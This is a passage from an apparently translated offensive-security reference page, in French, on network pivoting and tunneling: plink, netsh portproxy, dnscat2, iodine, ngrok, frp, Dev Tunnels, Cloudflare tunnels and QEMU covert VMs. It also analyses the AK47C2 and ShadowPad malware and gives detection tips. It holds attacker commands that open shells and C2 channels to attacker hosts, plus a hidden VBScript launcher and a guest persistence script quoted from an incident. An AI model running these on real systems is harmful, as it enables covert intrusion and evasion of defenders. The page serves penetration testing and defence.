Utilisez `-P` en majuscule pour le port SSH. `-pw` est conservé pour des raisons de compatibilité, mais expose le mot de passe dans la liste des processus ; privilégiez l’authentification par clé ou `-pwfile` lorsque cela est possible.<sup>[[22]](#references)[[23]](#references)</sup>

Comme ce binaire sera exécuté sur la machine victime et qu’il s’agit d’un client SSH, ouvrez le service SSH et le port pour la connexion inverse ; l’exemple ci-dessous utilise `-R` pour transférer un port accessible localement vers la machine de l’attaquant.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## <span class="translation-source-anchor" id="windows-netsh"></span>netsh Windows

### Port2Port

Utilisez un contexte disposant des autorisations requises par l’hôte pour créer ou modifier des règles `portproxy` persistantes. Microsoft documente les formes `v4tov4` d’ajout, d’affichage et de suppression utilisées ci-dessous.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Déploiement de `portproxy` via une tâche planifiée

Lorsque des identifiants d’administrateur sont disponibles, l’exécution à distance du Planificateur de tâches peut installer une règle de transfert native sans téléverser de relais dédié. Par exemple, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) peut configurer un pivot à l’écoute sur TCP/443 et relayer la connexion vers un service SMB interne.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

La règle est persistante : répertoriez-la avec `netsh interface portproxy show v4tov4` et supprimez-la explicitement après les tests. N’oubliez pas que `portproxy` assure uniquement le transfert ; le pare-feu de l’hôte doit également autoriser le port d’écoute.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Camouflage de port filtré par source avec WinDivert

Avec des privilèges administrateur permettant de charger un pilote de paquets, un implant Windows peut conserver son écouteur sur un port local élevé tout en se faisant passer pour un port de service existant auprès d’un contrôleur sélectionné. Dans la conception WinDivert décrite, le filtre entrant correspondait **à la fois** au port de destination TCP public et à une adresse IP source configurée, réécrivait la destination vers l’écouteur local de la porte dérobée et réécrivait les ports source sortants vers le port du service public. Contrairement à `netsh portproxy` ou à une [redirection PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) générale, ce filtre laisse le port public disponible pour le service légitime pour les autres adresses source.<sup>[[68]](#references)</sup>

L’implant vérifiait la présence de `0x11223344` dans les connexions redirigées ; seules les sessions correspondantes accédaient au traitement des commandes. Il redirigeait les sessions ne correspondant pas au critère vers le véritable service sur `127.0.0.1:<external_port>`, de sorte qu’un déclencheur incorrect ne risque pas de perturber le service. Ce modèle nécessite le pilote, un écouteur interne, un filtrage des sources, une réécriture de port **bidirectionnelle** et une voie de repli fonctionnelle ; la réécriture des seuls paquets entrants ne préserverait pas le port externe attendu dans les réponses.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP et Proxifier

Vous devez disposer d’un **accès RDP au système**.\
Téléchargement :

SocksOverRDP utilise les canaux virtuels dynamiques de Remote Desktop pour transporter une connexion SOCKS5 au sein d’une session RDP existante ; le plug-in client écoute sur `127.0.0.1:1080`, tandis que le composant serveur s’exécute sur la cible RDP.<sup>[[25]](#references)</sup>

1. [Binaires SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases) - Cet outil utilise les `Dynamic Virtual Channels` (`DVC`) de la fonctionnalité Remote Desktop Service de Windows. Les DVC servent à **tunnelliser des paquets via la connexion RDP**.
2. [Binaire portable Proxifier](https://www.proxifier.com/download/#win-tab)

Sur votre ordinateur client, chargez **`SocksOverRDP-Plugin.dll`** comme ceci :

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Nous pouvons maintenant nous **connecter** à la **victime** via **RDP** à l’aide de **`mstsc.exe`**, et nous devrions recevoir une **invite** indiquant que le **module SocksOverRDP est activé** et qu’il va **écouter** sur **127.0.0.1:1080**.

**Connectez-vous** via **RDP** , puis téléversez et exécutez le binaire `SocksOverRDP-Server.exe` sur la machine victime :

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Vérifiez maintenant sur votre machine (l’attaquant) que le port 1080 est à l’écoute :

```
netstat -antb | findstr 1080
```

Vous pouvez maintenant utiliser [**Proxifier**](https://www.proxifier.com/) pour acheminer le trafic par ce port.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Recherche de tunnels sur les canaux virtuels RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) est un autre tunnel sur canal virtuel RDP ; son nom de canal par défaut est `rdp2tcp`, bien qu’un opérateur puisse choisir un autre nom.<sup>[[56]](#references)</sup> La création et la fermeture des canaux sont consignées dans `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` sous les ID d’événement **132** et **148**. Recherchez `rdp2tcp` et les noms de canal rares ou aléatoires, puis comparez-les à ceux des canaux attendus, tels que `XPSRD`, `cliprdr` et `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Acheminer les applications graphiques Windows via un proxy

Vous pouvez faire naviguer les applications graphiques Windows par l’intermédiaire d’un proxy avec [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Dans **Profil -> Serveurs proxy** , ajoutez l’adresse IP et le port du serveur SOCKS.\
Dans **Profil -> Règles de proxification** , ajoutez le nom du programme à proxifier et les connexions vers les adresses IP voulues ; les règles de Proxifier peuvent cibler les applications, les hôtes de destination et les ports.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Créer un tunnel via un proxy NTLM

L’outil mentionné précédemment, **Rpivot**, peut relayer le trafic via un proxy qui utilise l’authentification NTLM. **OpenVPN** peut également acheminer le trafic via un tel proxy lorsqu’il est configuré avec un fichier d’authentification et la méthode NTLMv2 ; il s’agit d’un passage par le proxy, et non d’un contournement de son authentification.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm s’authentifie auprès de proxys NTLM en amont, expose des points d’écoute locaux et peut associer un port de tunnel local à un service de destination ; les clients peuvent ensuite utiliser ce port local.<sup>[[29]](#references)</sup>\
Par exemple, pour ce port de transfert 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Si vous configurez, par exemple, le service **SSH** de la victime pour qu’il écoute sur le port 443, vous pouvez vous y connecter via le port 2222 de l’attaquant.<sup>[[29]](#references)</sup>\
Vous pouvez également utiliser un **Meterpreter** qui se connecte à localhost:443 tandis que l’attaquant écoute sur le port 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) est une boîte à outils de proxy inverse .NET de Microsoft. Vous la trouverez ici : [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Tunneling DNS

### <span class="translation-source-anchor" id="iodine"></span>Iode

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine crée un tunnel IPv4 au moyen de requêtes DNS et utilise des interfaces TUN ; la configuration documentée nécessite les privilèges permettant de créer ces interfaces aux deux extrémités.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Le transport DNS a une surcharge supérieure à celle du TCP direct et est généralement lent ; vous pouvez établir une connexion SSH compressée via ce tunnel en utilisant :<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Téléchargez-le ici**](https://github.com/iagox86/dnscat2).

Dnscat2 établit un canal de commande et de contrôle chiffré via DNS ; les commandes du serveur et du client ci-dessous respectent l’usage documenté.<sup>[[32]](#references)</sup>

Si vous disposez plutôt d’une capture d’**exfiltration DNSCat non chiffrée**, consultez [Décodage des captures PCAP DNSCat et récupération du flux](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Ce processus d’analyse forensique a des prérequis différents de ceux nécessaires à la configuration d’un tunnel chiffré.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**Dans PowerShell**

Vous pouvez utiliser [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) pour exécuter un client dnscat2 dans PowerShell ; son fichier README documente les paramètres de `Start-Dnscat2` présentés ci-dessous.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Redirection de port avec dnscat**

La commande interactive `listen` de Dnscat2 associe un écouteur local à un hôte et à un port distants.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Modifier le DNS de proxychains

Proxychains-ng intercepte les connexions TCP liées dynamiquement et ne peut pas transporter UDP ni ICMP ; le proxy DNS est configurable. Examinez donc le fichier `proxychains.conf` installé et l’outil auxiliaire de résolution, au lieu de supposer qu’un résolveur public précis est utilisé. Les anciens scripts `proxyresolv` exposent `PROXY_DNS_SERVER` pour choisir le résolveur ; utilisez un résolveur accessible depuis le point de pivot lorsque des noms internes sont nécessaires.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Tunnels en Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>C2 personnalisé DNS TXT / HTTP JSON (AK47C2)

L’acteur Storm-2603 a créé un **C2 à double canal (« AK47C2 »)** qui détourne *uniquement* le trafic sortant **DNS** et **HTTP POST en clair** — deux protocoles rarement bloqués sur les réseaux d’entreprise.<sup>[[2]](#references)</sup>

1. **Mode DNS (AK47DNS)**
   • Génère un SessionID aléatoire de 5 caractères (par ex. `H4T14`).  
   • Ajoute `1` en préfixe pour les *requêtes de tâches* ou `2` pour les *résultats* , puis concatène différents champs (indicateurs, SessionID, nom de l’ordinateur).  
   • Chaque champ est **chiffré par XOR avec la clé ASCII `VHBD@H`**, encodé en hexadécimal et assemblé avec des points — le tout se terminant par le domaine contrôlé par l’attaquant :

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Les requêtes utilisent `DnsQuery()` pour les enregistrements **TXT** (et, en solution de repli, **MG**).  
   • Lorsque la réponse dépasse 0xFF octets, la porte dérobée **fragmente** les données en morceaux de 63 octets et insère les marqueurs :
     `s<SessionID>t<TOTAL>p<POS>` afin que le serveur C2 puisse les réordonner.

2. **Mode HTTP (AK47HTTP)**
   • Construit une enveloppe JSON :
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Le blob entier est soumis à un XOR avec `VHBD@H` → hexadécimal → puis envoyé dans le corps d’une requête **`POST /`** avec l’en-tête `Content-Type: text/plain`.
   • La réponse suit le même encodage et le champ `cmd` est exécuté avec `cmd.exe /c <command> 2>&1`.

Notes de l’équipe de défense
• Repérez les **requêtes TXT** inhabituelles dont le premier label est une longue chaîne hexadécimale et qui se terminent toujours par un domaine rare.  
• Une clé XOR constante suivie d’hexadécimal ASCII est facile à détecter avec YARA : `6?56484244?484` (`VHBD@H` en hexadécimal).  
• Pour HTTP, signalez les corps de requêtes POST text/plain qui ne contiennent que des caractères hexadécimaux et dont la longueur est un multiple de deux octets.

{{#note}}
Le canal maintient chaque label de sous-domaine dans la limite DNS de 63 octets, mais le respect du protocole ne le rend pas à lui seul discret ; les domaines rares, les longs labels hexadécimaux et le volume de requêtes restent des indicateurs de détection.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Tunneling ICMP

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans documente un tunnel IPv4 sur ICMP utilisant un périphérique TUN et des requêtes d’écho ICMP ; la configuration nécessite des privilèges suffisants pour créer l’interface.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Téléchargez-le ici**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng transporte les connexions TCP via ICMP et utilise les options `-p`, `-l`, `-r` et `-R` indiquées ci-dessous pour le proxy, l’écouteur local, l’hôte de destination et le port de destination.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) est un agent qui permet de mettre en ligne des services réseau locaux via un tunnel sécurisé ; son interface en ligne de commande documente les points de terminaison HTTP, TCP et d’URL de fichier, et le nom d’hôte du point de terminaison affiché peut varier selon le point de terminaison et le compte.<sup>[[39]](#references)</sup>

### Installation

- Créer un compte : https://ngrok.com/signup
- Téléchargement du client :

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Utilisations de base

**Documentation :** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_L’agent prend également en charge les options d’authentification et TLS, si nécessaire.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Tunnelisation TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Exposer des fichiers avec HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Intercepter les requêtes HTTP

_Utile pour XSS, SSRF, SSTI…_\
L’agent autonome expose par défaut son interface d’inspection HTTP à l’adresse `http://127.0.0.1:4040` ; cette interface est destinée au trafic HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tunneliser un service HTTP interne

L’option `--host-header=rewrite` réécrit l’en-tête HTTP `Host` transmis au serveur en amont afin qu’il corresponde au service local.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Exemple de configuration simple de ngrok.yaml

Cet exemple utilise la configuration v2 de l’agent ngrok ; les tunnels nommés utilisent `proto` et `addr`, et sont démarrés avec `ngrok start`.<sup>[[42]](#references)</sup> Il ouvre 3 tunnels :

- 2 TCP
- 1 HTTP avec exposition de fichiers statiques depuis /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Tunnels de développement Microsoft

Microsoft Dev Tunnels peut publier un service local reposant sur TCP via l’infrastructure de relais Microsoft. L’interface en ligne de commande de l’hôte crée un tunnel sortant, tandis que `devtunnel connect` recrée le port hébergé sur le client ; par défaut, les tunnels nécessitent une authentification, sauf si les contrôles d’accès sont volontairement assouplis.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Cela peut exposer RDP via `*.devtunnels.ms` sans ouvrir de nouvel écouteur entrant sur le périmètre. Cette méthode peut aussi être combinée à un tunnel de canal virtuel RDP tel que `rdp2tcp`, transformant la session RDP en pivot de second niveau pour du trafic TCP arbitraire.<sup>[[58]](#references)</sup>

Pour la détection, corrélez l’exécution de l’interface de ligne de commande Dev Tunnels avec le trafic DNS/TLS vers `*.devtunnels.ms` et les événements inattendus de canal virtuel RDP. Un tunnel authentifié n’est pas bénin simplement parce qu’il utilise un relais appartenant à Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Tunnel Cloudflare)

Le connecteur `cloudflared` de Cloudflare Tunnel établit des connexions sortantes ; les applications publiées peuvent acheminer du trafic HTTP, HTTPS, TCP, SSH et RDP, tandis que les tunnels rapides sont destinés au développement HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Commande sur une ligne pour un tunnel rapide

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Origine SOCKS5 (mode hérité)

L’option héritée `--socks5` indique à `cloudflared` que l’origine locale utilise SOCKS5 ; elle ne crée pas d’écouteur SOCKS5 local. Pour un tunnel géré, `originRequest.proxyType: socks` configure la gestion d’une origine SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Tunnels persistants avec DNS

La configuration d’un tunnel géré localement utilise les clés en minuscules `tunnel`, `credentials-file` et `url`, comme indiqué ci-dessous.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Démarrer le connecteur :

```bash
cloudflared tunnel run mytunnel
```

Le connecteur établit des connexions sortantes et négocie QUIC par défaut, avec repli sur HTTP/2 ; ne partez pas du principe que chaque déploiement utilise TCP/443. Exécutez-le avec uniquement les privilèges requis par votre déploiement.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (proxy inverse rapide)

[`frp`](https://github.com/fatedier/frp) est un proxy inverse écrit en Go qui prend en charge **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX et XTCP**. XTCP utilise le percement de NAT pair-à-pair, dont la réussite dépend du NAT. Depuis la version **v0.53.0** , il peut servir de **passerelle de tunnel SSH** : un hôte cible peut ainsi utiliser le client OpenSSH standard sans binaire `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Tunnel TCP inverse classique

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Utilisation de la nouvelle passerelle SSH (sans binaire frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

La commande ci-dessus publie le port **8080** de la machine victime sous la forme **attacker_ip:9000** , à l’aide du client OpenSSH standard, tandis que `frps` fournit la passerelle.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Connexions UDP inverses assistées par STUN

Les requêtes STUN Binding envoyées depuis un socket UDP peuvent révéler son adresse IP et son port réflexifs côté serveur, tandis qu’un trafic périodique maintient la liaison NAT active. Un serveur STUN public ne relaie pas des paquets de contrôle arbitraires.<sup>[[60]](#references)</sup> Une architecture de connexion inverse analysée conservait le même socket UDP pour un bref datagramme de contrôle, puis utilisait une *connexion TCP sortante distincte* pour récupérer et exécuter des commandes après réception du signal.<sup>[[59]](#references)</sup>

Pour recevoir le paquet UDP du contrôleur, une architecture doit tout de même partager le mappage avec ce contrôleur et respecter la politique de filtrage du NAT. Un filtrage dépendant de l’adresse ou du port peut accepter les réponses du serveur STUN, mais rejeter les paquets provenant d’un autre point de terminaison.<sup>[[60]](#references)[[61]](#references)</sup> Le chemin de rendez-vous de la porte dérobée analysée n’a pas été vérifié, donc la réception de réponses STUN ne prouve pas à elle seule que son canal de contrôle est accessible.<sup>[[59]](#references)</sup> Pour un autre protocole doté d’un mécanisme de rendez-vous explicite et d’un relais de secours, voir [le franchissement du NAT des caméras PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Tunnels dissimulés basés sur des VM avec QEMU

Le réseau en mode utilisateur de QEMU ne nécessite pas de privilèges root ou administrateur pour le réseau virtuel, et `-netdev user,hostfwd=...` redirige les connexions TCP, UDP, ou UNIX de l’hôte vers l’invité.<sup>[[51]](#references)</sup> TrustedSec a documenté une VM QEMU Tiny Core et une tentative de tunnel SSH inversé lors d’un incident où un EDR axé sur l’hôte pouvait ne pas détecter l’activité à l’intérieur de l’invité.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Commande rapide sur une seule ligne

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• La commande ci-dessus lance un invité **Tiny Core Linux** avec 256 Mio de mémoire invitée et une image disque qcow2 ; l’image disque n’est pas un disque en RAM.
• Le port **2222/tcp** sur l’hôte Windows est redirigé de manière transparente vers le port **22/tcp** dans l’invité.  
• Du point de vue de l’attaquant, la cible expose simplement le port 2222 ; tous les paquets qui l’atteignent sont traités par le serveur SSH exécuté dans la VM.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Lancement furtif via VBScript

TrustedSec a observé des lancements de QEMU pilotés par VBS et des images Tiny Core dans l’incident cité plus haut.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

L’exécution du script avec `cscript.exe //B update.vbs` masque la fenêtre.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Persistance dans l’invité

L’incident cité décrit une persistance dans l’invité Tiny Core sans état via `/opt/bootlocal.sh` et `/opt/filetool.lst` :<sup>[[1]](#references)</sup>

1. Déposer la charge utile dans `/opt/123.out`  
2. Ajouter à `/opt/bootlocal.sh` :

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Ajouter `home/tc` et `opt` à `/opt/filetool.lst` afin que la charge utile soit archivée dans `mydata.tgz` à l’arrêt.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Considérations relatives à la télémétrie

• L’hôte expose toujours le processus QEMU, l’image qcow2 et tout écouteur redirigé vers l’hôte.
• Les analyses de processus limitées à l’hôte peuvent ne pas inspecter les processus invités, mais la virtualisation ne garantit pas l’évasion ; la télémétrie réseau, QEMU et des images peut toujours le révéler.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Conseils pour les défenseurs

• Déclencher une alerte en cas de **binaires QEMU/VirtualBox/KVM inattendus** dans des chemins accessibles en écriture aux utilisateurs.  
• Bloquer les connexions sortantes provenant de `qemu-system*.exe`.  
• Rechercher les ports d’écoute rares (2222, 10022, …) qui sont associés à une interface juste après le lancement de QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Nœuds relais IIS/HTTP.sys via `HttpAddUrl` (ShadowPad)

Check Point décrit le module IIS de ShadowPad comme transformant des serveurs Web périmétriques compromis en portes dérobées et nœuds relais en associant des préfixes d’URL via `HttpAddUrl`.<sup>[[3]](#references)</sup>

Le même rapport détaille les valeurs par défaut, les écouteurs génériques, le déchiffrement des paquets, les files de relais et la télémétrie de débogage résumés ci-dessous.<sup>[[3]](#references)</sup>

* **Valeurs de configuration par défaut** – si le fichier de configuration JSON du module omet des valeurs, celui-ci utilise des valeurs IIS par défaut plausibles (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Ainsi, IIS répond au trafic légitime avec la marque appropriée.
* **Interception générique** – les opérateurs fournissent une liste de préfixes d’URL séparés par des points-virgules (caractères génériques dans l’hôte et le chemin). Le module appelle `HttpAddUrl` pour chaque entrée ; HTTP.sys achemine alors les requêtes correspondantes vers le gestionnaire malveillant, tandis que les requêtes non correspondantes suivent le comportement normal d’IIS.
* **Premier paquet chiffré** – les deux premiers octets du corps de la requête servent de graine à un générateur pseudo-aléatoire personnalisé de 32 bits. Chaque octet suivant est soumis à un XOR avec le flot de clés généré avant l’analyse du protocole :

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orchestration du relais** – le module gère deux listes : « serveurs » (nœuds en amont) et « clients » (implants en aval). Les entrées sont supprimées si aucun signal de présence n’est reçu dans les ~30 secondes. Lorsque les deux listes ne sont pas vides, le module associe le premier serveur disponible au premier client disponible et achemine simplement les octets entre leurs sockets jusqu’à ce que l’un des deux côtés ferme la connexion.
* **Télémétrie de débogage** – la journalisation facultative enregistre l’adresse IP source, l’adresse IP de destination et le nombre total d’octets transférés pour chaque association. Les enquêteurs se sont appuyés sur ces indices pour reconstituer le maillage ShadowPad reliant plusieurs victimes.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Autres outils à consulter

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Se cacher dans l’ombre : tunnels furtifs via la virtualisation QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Avant ToolShell : exploration des opérations de ransomware antérieures de Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Au cœur d’Ink Dragon : dévoiler le réseau de relais et le fonctionnement interne d’une opération offensive furtive](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README d’Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
